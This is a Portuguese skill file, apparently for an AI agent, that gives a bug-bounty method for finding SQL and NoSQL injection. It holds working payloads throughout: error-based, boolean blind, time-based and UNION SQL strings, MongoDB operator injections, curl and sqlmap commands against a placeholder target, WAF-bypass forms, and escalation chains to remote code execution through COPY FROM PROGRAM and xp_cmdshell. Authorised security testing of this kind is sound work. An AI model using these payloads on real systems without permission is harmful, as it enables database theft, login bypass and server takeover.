---
name: hunt-sqli
description: "Caça a injeção SQL e NoSQL: parâmetros GET/POST/JSON/headers/cookies, técnicas error-based, boolean blind, time-based, UNION e ORM bypass. Use em qualquer endpoint que consulte banco de dados."
---

# Caça a SQLi / NoSQLi

Use quando o alvo tenha qualquer endpoint que consulte banco de dados: busca, filtro, sort, login, lookup por ID, API ou parâmetro que possa chegar a uma query.

## Alvos de maior valor

- SaaS multi-tenant.
- E-commerce/pagamento.
- Endpoints `/search`, `/filter`, `/sort`, `/report`.
- Subdomínios regionais/legados.
- Plugins de CMS.
- Ferramentas internas expostas (Airflow, GitLab, Jenkins).

## Sinais

### Padrões de URL

```
/search?q=
/filter?category=
/sort?by=&order=
/report?start_date=&end_date=
/api/v1/items?id=
/index.php?id=
?page=&limit=&offset=
```

### Headers

- `X-Powered-By: PHP` → provável MySQL.
- `X-Powered-By: Express` → possível MongoDB.
- Mensagens de erro do banco na resposta.

## Metodologia

1. Enumerar todos os vetores de entrada (GET, POST JSON, headers, cookies).
2. Identificar stack de banco.
3. Estabelecer baseline de resposta (tamanho, status, tempo).
4. Enviar probes error-based: `'`, `"`, `` ` ``.
5. Testar boolean blind:
   - `param=1 AND 1=1--`
   - `param=1 AND 1=2--`
6. Testar time-based blind:
   - MySQL: `' AND SLEEP(5)--`
   - Postgres: `'; SELECT pg_sleep(5)--`
   - MSSQL: `'; WAITFOR DELAY '0:0:5'--`
7. NoSQL (MongoDB):
   - JSON: `{"username":{"$gt":""}}`
   - Query string: `username[$ne]=invalid`
8. Automatizar confirmação com `sqlmap`.
9. Escalar impacto: `UNION`, `INFORMATION_SCHEMA`, file read/write, `xp_cmdshell`, `COPY FROM PROGRAM`.

## Payloads iniciais

```sql
'
''
')
"))
' OR '1'='1
' OR 1=1--
" OR 1=1--
admin'--

-- Boolean
' AND 1=1--
' AND 1=2--

-- Time MySQL
' AND SLEEP(5)--
1; SELECT SLEEP(5)--

-- Time Postgres
'; SELECT pg_sleep(5)--

-- Time MSSQL
'; WAITFOR DELAY '0:0:5'--

-- UNION
' ORDER BY 1--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT 1,database(),3--
```

## NoSQL

```json
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$regex":".*"}}
{"$where":"this.username == this.password"}
```

## Comandos úteis

```bash
# baseline
curl -o /dev/null -s -w "%{time_total}\n" "https://alvo/search?q=teste"

# inject
curl -o /dev/null -s -w "%{time_total}\n" "https://alvo/search?q=teste' AND SLEEP(5)--"

# sqlmap
sqlmap -u "https://alvo/search?q=teste" --dbs --level=3 --risk=2 --batch
sqlmap -u "https://alvo/api/filter" --data="category=eletronicos&sort=preco" --dbs --batch
```

## Bypass de WAF

```sql
SELECT/**/username/**/FROM/**/users
SeLeCt UsErNaMe FrOm UsErS
' || '1'='1
UNION ALL SELECT
/*!50000SELECT*/ username FROM users
```

## Validação

Antes de reportar:

1. **O que o atacante faz?** Extrai versão/nome do DB, prova delay, extrai linha de `information_schema.tables`, bypassa login.
2. **O que a vítima perde?** PII, credenciais, dados de negócio.
3. **Reproduz em 10 minutos?** Um comando curl ou Burp repeater, sem estado efêmero.

## Cadeias

- SQLi → `pg_read_server_files` / `COPY FROM PROGRAM` → RCE.
- SQLi → leitura da tabela `users` → mass IDOR.
- SQLi → reset token → account takeover.

## Relacionadas

- `hunt-rce` — SQLi para RCE.
- `hunt-idor` — IDs/UUIDs extraídos alimentam IDOR.
- `hunt-auth-bypass` — login bypass via SQLi.
